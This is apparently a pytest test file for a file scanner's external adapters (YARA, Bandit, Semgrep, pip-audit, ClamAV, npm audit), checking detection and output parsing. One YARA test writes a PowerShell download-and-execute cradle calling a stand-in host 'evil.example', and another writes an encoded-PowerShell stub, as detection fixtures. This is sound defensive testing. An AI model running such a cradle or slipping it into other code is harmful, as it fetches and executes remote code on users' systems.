"""Tests for the optional external scanner adapters.

Availability is checked honestly: a test for an engine only runs when that
engine is installed. Missing engines must report `available() == (False, reason)`
— never be faked.
"""
from __future__ import annotations

import json
from pathlib import Path

import pytest

from backend.scanner import external
from backend.scanner.base import ScanContext, sha256_file
from backend.scanner.filetype import detect_type, is_text_file


def _ctx(path: Path) -> ScanContext:
    with open(path, "rb") as f:
        head = f.read(4096)
    return ScanContext(
        path=path, size=path.stat().st_size, sha256=sha256_file(path),
        file_type=detect_type(path, head), is_text=is_text_file(path, head),
        text=path.read_text(encoding="utf-8", errors="replace") if is_text_file(path, head) else None,
        raw_head=head,
    )


# --------------------------------------------------------------------------- YARA
def test_yara_rules_compile_and_detect_powershell_encoded(fixtures_dir):
    y = external.YaraScanner()
    ok, reason = y.available()
    if not ok:
        pytest.skip(f"yara-python not installed ({reason})")
    f = fixtures_dir / "encoded.ps1"
    blob = "A" * 120
    f.write_text(f"powershell.exe -enc {blob}\n")
    findings = y.scan(f, _ctx(f))
    assert any("PowerShell_Encoded_Payload" in x.threat_category for x in findings)
    assert all(x.detection_status == "confirmed" for x in findings)


def test_yara_detects_powershell_cradle(fixtures_dir):
    y = external.YaraScanner()
    ok, _ = y.available()
    if not ok:
        pytest.skip("yara-python not installed")
    f = fixtures_dir / "dropper.ps1"
    f.write_text("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/p.ps1')\n")
    findings = y.scan(f, _ctx(f))
    assert any("YARA" in x.threat_category for x in findings)


def test_yara_clean_file_has_no_matches(fixtures_dir):
    y = external.YaraScanner()
    ok, _ = y.available()
    if not ok:
        pytest.skip("yara-python not installed")
    f = fixtures_dir / "clean.ps1"
    f.write_text("Write-Host 'hello world'\n")
    assert y.scan(f, _ctx(f)) == []


def test_yara_not_available_reason_is_honest(monkeypatch):
    # Simulate a missing engine: constructor fails to import yara.
    import builtins

    real_import = builtins.__import__

    def fake_import(name, *a, **kw):
        if name == "yara":
            raise ImportError("no yara")
        return real_import(name, *a, **kw)

    monkeypatch.setattr(builtins, "__import__", fake_import)
    y = external.YaraScanner()
    ok, reason = y.available()
    assert ok is False
    assert "yara" in reason.lower()


# --------------------------------------------------------------------------- Bandit
def test_bandit_detects_shell_true(fixtures_dir):
    b = external.BanditScanner()
    ok, _ = b.available()
    if not ok:
        pytest.skip("bandit not installed")
    f = fixtures_dir / "bad.py"
    f.write_text("import subprocess\nsubprocess.call('ls', shell=True)\n")
    findings = b.scan(f, _ctx(f))
    assert any("B602" in x.threat_category or "shell=True" in x.threat_category for x in findings)
    assert all(x.detection_status == "vulnerability" for x in findings)


def test_bandit_skips_non_python(fixtures_dir):
    b = external.BanditScanner()
    f = fixtures_dir / "notes.txt"
    f.write_text("hello")
    assert b.scan(f, _ctx(f)) == []


# --------------------------------------------------------------------------- Semgrep
def test_semgrep_detects_eval(fixtures_dir):
    s = external.SemgrepScanner()
    ok, _ = s.available()
    if not ok:
        pytest.skip("semgrep not installed")
    f = fixtures_dir / "eval_sample.py"
    f.write_text("def run(x):\n    return eval(x)\n")
    findings = s.scan(f, _ctx(f))
    # Semgrep's registry ruleset needs network on first run; if the ruleset
    # could not be fetched the scanner honestly returns nothing.
    if not findings:
        pytest.skip("semgrep registry rules not available offline")
    assert any("eval" in x.threat_category.lower() for x in findings)


# --------------------------------------------------------------------------- pip-audit (parsing + dedupe)
def test_pip_audit_parses_and_dedupes(monkeypatch, fixtures_dir):
    s = external.PipAuditScanner()
    s._bin = "pip-audit"  # pretend available
    payload = {
        "dependencies": [
            {"name": "requests", "version": "2.19.0", "vulns": [
                {"id": "PYSEC-1", "description": "dup one", "fix_versions": [{"fixed_version": "2.20.0"}]},
                {"id": "PYSEC-1", "description": "dup one", "fix_versions": [{"fixed_version": "2.21.0"}]},
                {"id": "CVE-2020-0001", "description": "real cve", "fix_versions": [{"fixed_version": "2.22.0"}]},
            ]},
        ]
    }

    class _Proc:
        stdout = json.dumps(payload)
        stderr = ""
        returncode = 1

    monkeypatch.setattr(external.subprocess, "run", lambda *a, **kw: _Proc())
    f = fixtures_dir / "requirements.txt"
    f.write_text("requests==2.19.0\n")
    findings = s.scan(f, _ctx(f))
    cats = [x.threat_category for x in findings]
    assert len(findings) == 2, "duplicate fix-version rows must be collapsed"
    assert any("PYSEC-1" in c for c in cats)
    assert any("CVE-2020-0001" in c for c in cats)
    cve = next(x for x in findings if "CVE-2020-0001" in x.threat_category)
    assert cve.severity == "High"
    assert "2.22.0" in cve.remediation


def test_pip_audit_only_supports_requirements_files(fixtures_dir):
    s = external.PipAuditScanner()
    other = fixtures_dir / "notes.txt"
    other.write_text("x")
    assert s.scan(other, _ctx(other)) == []


# --------------------------------------------------------------------------- ClamAV
def test_clamav_availability_reports_reason_when_missing(monkeypatch):
    monkeypatch.setattr(external, "_which", lambda name: None)
    c = external.ClamAVScanner()
    ok, reason = c.available()
    assert ok is False
    assert "ClamAV" in reason or "clamscan" in reason


def test_clamav_scan_parses_found_line(monkeypatch, fixtures_dir):
    monkeypatch.setattr(external, "_which", lambda name: "clamscan")
    monkeypatch.setattr(external, "_clamav_database_dir", lambda: "/fake/db")
    c = external.ClamAVScanner()
    c._clamd = None
    c._clamscan = "clamscan"
    c._db = "/fake/db"

    class _Proc:
        stdout = "/tmp/eicar.txt: Eicar-Test-Signature FOUND\n"
        stderr = ""
        returncode = 1

    monkeypatch.setattr(external.subprocess, "run", lambda *a, **kw: _Proc())
    f = fixtures_dir / "sample.txt"
    f.write_text("x")
    findings = c.scan(f, _ctx(f))
    assert len(findings) == 1
    assert "Eicar-Test-Signature" in findings[0].threat_category
    assert findings[0].detection_status == "confirmed"


# --------------------------------------------------------------------------- npm audit parsing
def test_npm_audit_parses_vulnerabilities(monkeypatch, fixtures_dir):
    s = external.NpmAuditScanner()
    s._bin = "npm"
    payload = {"vulnerabilities": {
        "lodash": {"severity": "high", "via": [{"title": "Prototype Pollution"}],
                   "fixAvailable": {"name": "lodash", "version": "4.17.21"}},
    }}

    class _Proc:
        stdout = json.dumps(payload)
        stderr = ""
        returncode = 1

    monkeypatch.setattr(external.subprocess, "run", lambda *a, **kw: _Proc())
    f = fixtures_dir / "package-lock.json"
    f.write_text("{}")
    (fixtures_dir / "package.json").write_text("{}")
    findings = s.scan(f, _ctx(f))
    assert len(findings) == 1
    assert findings[0].severity == "High"
    assert "4.17.21" in findings[0].remediation
    assert "Prototype Pollution" in findings[0].explanation


# --------------------------------------------------------------------------- resolver
def test_find_tool_returns_none_for_unknown():
    assert external.find_tool("definitely-not-a-real-scanner-xyz") is None


def test_find_tool_finds_python_itself():
    import sys
    hit = external.find_tool(Path(sys.executable).stem)
    assert hit is not None
